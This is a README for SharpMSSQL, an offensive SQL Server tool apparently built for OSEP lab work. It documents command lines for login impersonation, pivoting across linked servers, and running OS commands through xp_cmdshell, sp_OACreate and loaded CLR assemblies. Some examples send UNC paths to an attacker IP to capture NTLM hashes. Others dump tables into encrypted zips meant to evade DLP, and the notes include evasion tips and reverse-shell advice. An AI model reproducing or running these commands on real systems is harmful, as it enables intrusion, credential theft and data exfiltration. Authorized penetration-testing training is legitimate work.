# SharpMSSQL

## 🏗 架構

```
   ┌────────────┐
   │ SharpMSSQL │
   └──────┬─────┘
          │
   ┌──────▼───────────┐
   │ Credential       │  --impersonate <login>
   │  Impersonate     │
   └──────┬───────────┘
          │
   ┌──────▼───────────┐
   │ Linked Server    │  -L dc01,appsrv01
   │   Chain          │
   └──────┬───────────┘
          │
   ┌──────▼──────────────────────────┐
   │ Operation                       │
   │  Exec SQL / xp_dirtree /        │  --sql / -M xp_dirtree / xp_cmdshell
   │  xp_cmdshell / sp_OACreate /    │         / sp_OACreate / loaddll
   │  load dll                       │
   └──────┬──────────────────────────┘
          │
   ┌──────▼───────┐
   │  Output      │  --output csv|sqldump --output-file out.csv
   │  csv/sqldump │
   └──────┬───────┘
          │
   ┌──────▼───────┐
   │  Stdout      │  --no-stdout
   │  print/no    │
   └──────────────┘
```

每一層都**可選**,操作層可以任意搭配 Credential + Chain + Output。

---

## 📦 CLI 旗標

| 層 | 旗標 | 說明 |
|---|------|-----|
| **Credential** | `--impersonate <login>` | 執行 `EXECUTE AS LOGIN = '<login>'`,後面所有操作都用此身份 |
| **Chain** | `-L dc01` / `-L dc01,appsrv01` | 設定 linked server 鏈,後面所有操作自動包 `OPENQUERY` 或 `EXEC ... AT` |
| **Operation** | `--sql "<query>"` | 任意 SELECT (無 chain 直接跑 / 有 chain 用 OPENQUERY) |
| | `-M xp_dirtree <UNC>` | UNC 注入 (17.1.3) |
| | `-M xp_cmdshell enable\|disable\|<cmd>` | xp_cmdshell (17.2.2) |
| | `-M sp_OACreate -c <cmd>` | OLE Automation (17.2.2) |
| | `-M loaddll -c <arg>` | 內建 CLR cmdExec (17.2.3) |
| | `-M loaddll --dll <path> --method <name> -c <arg>` | 自訂 CLR DLL |
| | `-M impersonate` | 列可 impersonate 的 login (獨立列舉) |
| | `-M linkedserver` | 列 linked server + OPENQUERY 探測遠端身份、server role、pivot 候選 |
| **Output** | `--output csv\|sqldump` | 輸出格式 |
| | `--output-file <path>` / `-o <path>` | 輸出檔 |
| | `--zip [password]` | 壓縮輸出檔成 `.zip`,原檔刪除;有密碼 → PKZIP 加密 |
| **Stdout** | `--no-stdout` | 不印到終端 (搭 `--output` 用,file-only) |

---

## 🚀 範例

### 1. 連線測試 (身份識別)

#### 1a. Kerberos / NTLM (預設,用當前 Windows 身份)

```powershell
SharpMSSQL.exe dc01.corp1.com master
```

輸出:
```
Auth success! (Integrated Security)
Logged in as: corp1\offsec
Mapped to the user: guest
User is a member of public role
User is NOT a member of sysadmin role
```

#### 1b. SQL Server 帳密登入

```powershell
SharpMSSQL.exe -u sa -p Passw0rd! dc01.corp1.com master
```

輸出:
```
Auth success! (SQL Auth as [sa])
Logged in as: sa
Mapped to the user: dbo
User is a member of public role
User is a member of sysadmin role
```

> **⚠️ OPSEC**:`-p` 密碼會留在:
> - 本機 shell history (PowerShell 的 `~/.config/.../ConsoleHost_history.txt`)
> - `tasklist /v` / `ps` / `Get-Process -IncludeUserName` 看得到命令列
> - SQL Server 的 Audit log 若開啟
>
> 紅隊實戰環境請優先用 Kerberos;有 lab/合法授權才用 `-u -p`。

### 2. 任意 SQL

```powershell
SharpMSSQL.exe dc01.corp1.com master --sql "SELECT SYSTEM_USER"
```

### 3. xp_dirtree (UNC 注入 → Net-NTLMv2)

```powershell
SharpMSSQL.exe dc01.corp1.com master -M xp_dirtree "\\192.168.119.120\test"
```

### 4. xp_cmdshell

```powershell
SharpMSSQL.exe dc01.corp1.com master -M xp_cmdshell enable
SharpMSSQL.exe dc01.corp1.com master -M xp_cmdshell "whoami"
SharpMSSQL.exe dc01.corp1.com master -M xp_cmdshell disable
```

### 5. sp_OACreate (OLE fire-and-forget)

```powershell
SharpMSSQL.exe dc01.corp1.com master -M sp_OACreate -c "whoami"
SharpMSSQL.exe dc01.corp1.com master -M sp_OACreate -c "cmd /c echo pwn > C:\tmp\p.txt"
```

### 6. 載入 CLR DLL

#### 6a. One-shot (預設,atomic init + exec + clean)

```powershell
# 預設 cmdExec
SharpMSSQL.exe dc01.corp1.com master -M loaddll -c "whoami"

# 自訂 DLL
SharpMSSQL.exe dc01.corp1.com master -M loaddll `
    --dll "C:\tools\OtherDll.dll" `
    --method MethodInDll `
    -c ParamForMethod
```

#### 6b. 三階段 session (省掉重複 init/clean 的 RTT)

```powershell
# Stage 1 — 鋪 ASSEMBLY + PROCEDURE (一次)
SharpMSSQL.exe dc01.corp1.com master --impersonate sa -M loaddll --init

# Stage 2 — 連跑多個命令 (每個 ~1 RTT)
SharpMSSQL.exe dc01.corp1.com master --impersonate sa -M loaddll --exec -c "whoami"
SharpMSSQL.exe dc01.corp1.com master --impersonate sa -M loaddll --exec -c "net user /domain"
SharpMSSQL.exe dc01.corp1.com master --impersonate sa -M loaddll --exec -c "dir \\192.168.45.152\test"

# Stage 3 — 收尾 (必做,否則 msdb 會留 ASSEMBLY/PROCEDURE)
SharpMSSQL.exe dc01.corp1.com master --impersonate sa -M loaddll --clean
```

> **⚠️ OPSEC**:`--init` 之後 → `--clean` 之前,`msdb..sys.assemblies` 會
> 一直看得到 `cmdexec` 這個 CLR assembly。單發操作用 one-shot 比較安全。

### 7. 列舉 (獨立操作)

```powershell
SharpMSSQL.exe dc01.corp1.com master -M impersonate
SharpMSSQL.exe dc01.corp1.com master -M linkedserver
```

`-M linkedserver` 會自動對每台 linked server 透過 OPENQUERY 探測遠端身份和
server-role 成員,OSEP 的 pivot 判斷直接一眼看出,而且 Suggested next
會把實際用的 server / db / 認證旗標都帶進去可以直接 copy-paste:

```
[*] Linked server: APPSRV01
    data_source          APPSRV01
    remote_identity      sa   <-- PIVOT TARGET (sysadmin)
    remote_db_user       dbo
    remote_server_roles  sysadmin,serveradmin,securityadmin,dbcreator
    is_rpc_out_enabled   True   (EXEC...AT works)
    is_data_access       True   (OPENQUERY works)

[!] PIVOT CANDIDATES - remote sysadmin reachable via:
    - APPSRV01 (as sa)

    Suggested next:
    SharpMSSQL.exe dc01.corp1.com master -L APPSRV01 --sql "SELECT SYSTEM_USER"
    SharpMSSQL.exe dc01.corp1.com master -L APPSRV01 -M xp_cmdshell "whoami"
```

- **不查 `sys.linked_logins`**:該 catalog 常因欠 VIEW ANY DEFINITION 看不到,
  而且 probe 成功時 mapping 的 config 細節無關緊要
- **Chain 延伸**:若已經有 `-L dc01` 在跑,Suggested next 的 `-L` 會自動疊成
  `-L dc01,APPSRV01` 而不是取代
- **機讀**:搭 `--output csv` / `-q` 會多輸出 10 欄 tabular row
  (name / data_source / rpc_out / data_access / remote_identity /
  remote_db_user / remote_server_roles / remote_server / remote_version /
  probe_status)

### 8. 管線組合 — **這是新架構的真正威力**

```powershell
# impersonate sa 然後跑 whoami
SharpMSSQL.exe dc01.corp1.com master --impersonate sa -M xp_cmdshell "whoami"

# 跨 linked server chain 跑 xp_cmdshell (dc01 上)
SharpMSSQL.exe appsrv01.corp1.com master -L dc01 -M xp_cmdshell "whoami"

# Come Home To Me — 雙層 loopback,在 appsrv01 上以 sa 跑
SharpMSSQL.exe appsrv01.corp1.com master -L dc01,appsrv01 --sql "SELECT SYSTEM_USER"

# 全套:impersonate sa + chain + xp_cmdshell
SharpMSSQL.exe appsrv01.corp1.com master `
    --impersonate sa `
    -L dc01,appsrv01 `
    -M xp_cmdshell "whoami"
```

### 9. 輸出

```powershell
# 同時 stdout + CSV
SharpMSSQL.exe dc01 master --sql "SELECT * FROM sys.databases" --output csv -o dbs.csv

# 只寫 sqldump 檔,不印到終端
SharpMSSQL.exe dc01 master --sql "SELECT * FROM users" --output sqldump -o dump.sql --no-stdout

# 搭 chain,把 dc01 的結果存成 CSV
SharpMSSQL.exe appsrv01 master -L dc01 --sql "SELECT name FROM master.sys.databases" -o dbs.csv --output csv
```

### 9b. 壓縮輸出 (`--zip`)

```powershell
# 無密碼 — 純壓縮 (省頻寬)
SharpMSSQL.exe dc01 master --sql "SELECT * FROM users" --output csv -o users.csv --zip
#   → 產生 users.csv.zip,users.csv 自動刪除

# 有密碼 — 傳統 PKZIP 加密 (ZipCrypto)
SharpMSSQL.exe dc01 master --sql "SELECT * FROM users" --output csv -o users.csv --zip=S3cr3t!
#   → users.csv.zip 以密碼 "S3cr3t!" 加密 (7-Zip / WinRAR / Explorer 可解)

# 等價寫法 (把密碼放 flag 後面)
SharpMSSQL.exe dc01 master --sql "..." --output csv -o users.csv --zip S3cr3t!

# 搭 sqldump
SharpMSSQL.exe dc01 master --sql "SELECT * FROM users" --output sqldump -o dump.sql --zip=p@ss --no-stdout
```

> **⚠️ OPSEC**:
> - 密碼會出現在命令列 (`tasklist /v` 看得到)
> - 傳統 PKZIP (ZipCrypto) 加密**抗暴力破解能力弱** — only 用來防止路徑上的
>   被動 DLP / 偶爾被瞄一眼。對抗 forensics 請用 7-Zip AES256 或 GPG。
> - 想「無密碼」但又把 `--zip` 放中間 → 用 `--zip=` 空字串語法消除歧義,
>   否則下一個非 `-` 的 token 會被吃成密碼。

---

## 🔁 向後相容

| 舊語法 | 新管線語法 |
|--------|-----------|
| `-M impersonate sa` | `--impersonate sa` |
| `-M linkedserver dc01 --sql X` | `-L dc01 --sql X` |
| `-M linkedserver dc01,hop --sql X` | `-L dc01,hop --sql X` |

舊語法仍能跑,內部由 `Options.Parse` 轉換成新管線。

---

## 🧱 專案結構

```
D:\Project\SharpMSSQL\
├── README.md                         (本檔)
├── CLAUDE.md                         (Claude Code 工作手冊,給未來 session)
├── .gitignore
├── SharpMSSQL.sln
├── cmdExec-Assembly\
│   ├── cmdExec.cs                    (OSEP Listing 40 完整 CLR assembly)
│   └── Build.ps1                     (編 DLL + 貼 hex 進 LoadDllModule)
└── SharpMSSQL\
    ├── SharpMSSQL.csproj
    ├── Program.cs                    (管線 dispatch + --zip post-close hook)
    ├── Options.cs                    (CLI 參數 + 新旗標 + 向後相容)
    ├── Chain.cs                      (WrapRead / WrapExec — 多層自動引號 escape)
    ├── OutputSink.cs                 (IOutputSink + Stdout/Quiet/CSV/SqlDump/Tee/Null)
    ├── SqlSession.cs                 (管線核心:Open/Impersonate/SetChain/Read/Exec Chained)
    ├── ZipHelper.cs                  (手刻 ZIP + CRC-32 + 傳統 PKZIP (ZipCrypto) 加密)
    └── Modules\
        ├── IdentityModule.cs         (預設身份識別,支援 chain 逐跳)
        ├── RawSqlModule.cs           (--sql,走 OPENQUERY chain)
        ├── XpDirtreeModule.cs        (走 EXEC AT chain)
        ├── XpCmdShellModule.cs       (enable/disable/exec 都走 EXEC AT chain)
        ├── SpOACreateModule.cs       (走 EXEC AT chain,整個 batch 當字串)
        ├── LoadDllModule.cs          (ASSEMBLY+PROC+EXEC+DROP 都走 EXEC AT chain)
        ├── ImpersonateModule.cs      (列舉可 impersonate 的 login)
        └── LinkedServerModule.cs     (列舉 linked server + 遠端 OPENQUERY probe,含 PIVOT 判斷)
```

---

## 🔨 編譯

### SharpMSSQL.exe

```powershell
msbuild D:\Project\SharpMSSQL\SharpMSSQL.sln /p:Configuration=Release
```

需求:.NET Framework 4.5.2。

### cmdExec.dll (`-M loaddll` 的預設 CLR DLL)

```powershell
cd D:\Project\SharpMSSQL\cmdExec-Assembly
.\Build.ps1 -Hex -Install
# 自動編 DLL + 貼 hex 進 LoadDllModule.cs,重 build SharpMSSQL 後生效
```

需求:SQL Server SDK (提供 `Microsoft.SqlServer.Server.dll`)。

備位方案:把 `cmdExec.dll` 複製到 SharpMSSQL.exe 旁邊,執行時自動讀。

---

## ⚠️ OPSEC 要點

- **`-M xp_cmdshell`** 用完記得 `disable` 收尾
- **`sp_OACreate`** fire-and-forget,無 stdout — 用 OOB 驗證
- **`loaddll`** 預設 `DROP PROCEDURE` + `DROP ASSEMBLY` 收尾
- **`--impersonate`** 在 session.Dispose 時自動 `REVERT`
- **多層 chain 跑 reverse shell** 時 shellcode 務必 `EXITFUNC=thread`,否則斷線會把 SQL process 殺掉
- **`--output`** 把敏感結果寫檔前思考誰能讀:預設 UTF-8 無 BOM (sqldump) / UTF-8 with BOM (csv)
- **`--zip <password>`** 密碼會在 `tasklist /v` / shell history 露餡;傳統 PKZIP
  加密防不住 forensic brute force,只擋被動 DLP 或偷瞄。要強加密請 pipe 給 7z AES256 或 GPG

---

